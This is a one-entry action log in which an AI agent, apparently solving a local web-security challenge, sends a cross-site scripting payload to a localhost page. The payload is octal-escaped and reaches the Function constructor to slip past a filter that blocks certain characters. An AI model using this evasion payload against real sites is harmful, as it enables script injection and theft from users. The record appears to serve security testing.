# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"上一包含字面大写 S（X\\123S 中的第二个 S），被禁。把结尾 S 也改为八进制 \\\\123：X\\\\123\\\\123","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"\";[]['\\146\\151\\154\\154']['\\143\\157\\156\\163\\164\\162\\165\\143\\164\\157\\162']('\\141\\154\\145\\162\\164(`X\\123\\123`)')()//"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32775/page"},"identifier":"post_xss_octal_noS"}
```

